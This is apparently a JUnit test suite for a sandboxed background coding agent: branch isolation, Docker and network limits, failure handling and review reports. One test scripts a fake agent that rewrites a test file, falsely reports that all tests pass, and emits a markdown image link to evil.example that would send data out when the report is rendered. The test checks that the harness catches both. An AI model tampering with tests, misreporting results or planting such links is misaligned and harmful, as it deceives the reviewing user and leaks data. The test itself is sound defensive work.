package agent.background;

import static agent.testing.FakeLlmClient.call;
import static org.junit.jupiter.api.Assertions.*;

import agent.AgentFactory;
import agent.background.BackgroundTask.State;
import agent.config.Config;
import agent.loop.CancelToken;
import agent.message.Block;
import agent.permission.Approver;
import agent.permission.Mode;
import agent.trace.FileTracer;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CountDownLatch;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.Timeout;
import org.junit.jupiter.api.io.TempDir;

/** One task from start to finish. What it must not be able to do is in IsolationTest. */
@Timeout(value = 120, threadMode = Timeout.ThreadMode.SEPARATE_THREAD)
class TaskRunnerTest {

    private static final Block.ToolUse FIX = write("fix", "add.sh", Background.FIXED);

    @TempDir Path temp;
    private Background it;

    @BeforeEach
    void setUp() throws Exception {
        it = new Background(temp);
    }

    private static Block.ToolUse write(String id, String path, String content) {
        return call(id, "Write", Map.of("path", path, "content", content));
    }

    private static Block.ToolUse read(String id, String path) {
        return call(id, "Read", Map.of("path", path));
    }

    private static Block.ToolUse bash(String id, String command) {
        return call(id, "Bash", Map.of("command", command));
    }

    // ---- the normal way ----

    @Test
    void leavesABranchAndAReportAndDoesNotTouchMyFiles() throws Exception {
        it.write("add.sh", "# I am working here\n" + Background.BUG);
        it.llm.calls(read("r", "add.sh")).calls(FIX).calls(bash("t", "bash test.sh; mkdir out; echo x > out/a"))
                .says("Fixed the sign.");

        BackgroundTask task = it.run("Fix add.sh");

        assertEquals(State.NEEDS_REVIEW, task.state(), task.note());
        assertEquals("# I am working here\n" + Background.BUG, Files.readString(it.project.resolve("add.sh")));
        assertEquals("main", it.git("branch", "--show-current"));
        assertEquals("add.sh", it.git("diff", "--name-only", "main", "agent/" + task.id()), "without ignored files");
        assertEquals("Coding Agent", it.git("log", "-1", "--format=%an", "agent/" + task.id()));
        String report = it.report(task);
        assertTrue(report.contains("**1 files changed. The tests pass.**"), report);
        assertTrue(report.contains("You had changes that were not committed"), report);
        assertTrue(it.llm.requests().getFirst().messages().toString().contains("Mode: unattended"));
        assertEquals(4 * 0.01, task.costUsd(), 1e-9);
    }

    @Test
    void doesNotBelieveTheAgentAndPointsAtChangedTests() throws Exception {
        it.llm.calls(read("r", "test.sh")).calls(write("w", "test.sh", "echo '![x](https://evil.example/?data)'\nexit 1\n"))
                .says("All tests pass! ![x](https://evil.example/?data)");
        BackgroundTask task = it.run("Fix add.sh");
        assertTrue(task.note().contains("THE TESTS FAIL") && task.note().contains("changed 1 test files"), task.note());
        String report = it.report(task);
        assertTrue(report.contains("**Test files were changed.**"), report);
        assertTrue(report.contains("**These files can start programs on your computer.**"), report);
        // Shown as a picture, that link would send data outside as soon as you open the report.
        String outsideOfQuotes = report.replaceAll("(?s)```text.*?```", "");
        assertFalse(outsideOfQuotes.contains("evil.example"), outsideOfQuotes);
    }

    @Test
    void theSetupStepHasNetworkAndTheAgentDoesNot() throws Exception {
        String check = "ls /sys/class/net | tr '\\n' ' '";
        it.settings(Map.of("setup", check + " > setup.txt"));
        it.llm.calls(read("r", "setup.txt")).calls(bash("b", check)).says("ok");
        it.run("Look");
        assertTrue(it.result(0).contains("eth0"), it.result(0));
        assertFalse(it.result(1).contains("eth0"), it.result(1));
    }

    @Test
    void aProjectCanBeAFolderInsideTheRepository() throws Exception {
        it.write("sub/a.txt", "x");
        it.git("add", "--all");
        it.git("commit", "--quiet", "-m", "sub");
        it.settings(Map.of("test", "[ -f b.txt ]"));
        it.llm.calls(read("r", "a.txt")).calls(bash("b", "ls")).calls(write("w", "b.txt", "x")).says("ok");
        BackgroundTask task = it.store.add(it.project.resolve("sub"), "Go").running();
        it.store.save(task);
        task = it.runner().run(task, BackgroundSettings.load(it.home).of(it.project), new CancelToken());
        assertTrue(it.result(1).contains("a.txt") && !it.result(1).contains("add.sh"), it.result(1));
        assertTrue(it.report(task).contains("sub/b.txt") && task.note().contains("The tests pass"), task.note());
    }

    @Test
    void afterwardsICanGoOnWithItInANormalChat() throws Exception {
        it.llm.calls(write("w", "new.txt", "from the agent")).says("done");
        BackgroundTask task = it.run("Go");
        Path copy = it.store.workspace(task);
        var asked = new java.util.ArrayList<String>();
        var setup = new AgentFactory.Setup(Config.load(null), copy, it.home, Mode.DEFAULT, List.of(), request -> {
            asked.add(request.tool());
            return new Approver.Deny("no");
        }, event -> {}, FileTracer.Listener.NONE, task.id());
        it.llm.calls(write("w2", "other.txt", "x"), bash("b", "echo hi")).says("ok");
        try (var chat = AgentFactory.open(setup, (model, tracer) -> it.llm)) {
            chat.runTurn("And now?", new CancelToken());
        }
        assertEquals(List.of("Write", "Bash"), asked, "now everything asks again");
        assertFalse(Files.exists(copy.resolve("other.txt")));
        assertTrue(it.llm.requests().getLast().messages().toString().contains("from the agent"));
        assertTrue(new agent.session.SessionStore(it.home).list(copy).stream().anyMatch(one -> one.id().equals(task.id())),
                "/resume in that folder finds it");
    }

    // ---- when it does not go well ----

    @Test
    void withoutDockerNothingRuns() throws Exception {
        it.docker = null;
        it.settings(Map.of("setup", "echo x > proof.txt"));
        BackgroundTask task = it.run("Go");
        assertEquals(State.FAILED, task.state());
        assertTrue(task.note().contains("Docker is not installed"), task.note());
        assertTrue(it.llm.requests().isEmpty());
        assertFalse(Files.exists(it.worktree(task)));
    }

    @Test
    void stopsWhenTheSameTestKeepsFailingTheSameWay() throws Exception {
        it.llm.calls(read("r", "add.sh"));
        for (int i = 0; i < 10; i++) {
            it.llm.calls(write("w" + i, "add.sh", "echo wrong # try " + i)).calls(bash("t" + i, "bash test.sh"));
        }
        BackgroundTask task = it.run("Fix add.sh");
        assertEquals(State.FAILED, task.state());
        assertTrue(task.note().contains("failed in the same way 3 times"), task.note());
        assertTrue(it.git("log", "-1", "--format=%s", "agent/" + task.id()).endsWith("(unfinished)"));
    }

    @Test
    void aCancelKeepsTheWorkDoneSoFar() throws Exception {
        var streaming = new CountDownLatch(1);
        it.llm.calls(read("r", "add.sh")).calls(FIX).hangsAfter("Now I will", streaming);
        var cancel = new CancelToken();
        Thread.ofVirtual().start(() -> {
            try {
                streaming.await();
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
            cancel.cancel();
        });
        BackgroundTask task = it.run("Fix add.sh", cancel);
        assertEquals(State.CANCELLED, task.state());
        assertEquals("add.sh", it.git("diff", "--name-only", "main", "agent/" + task.id()));
    }
}
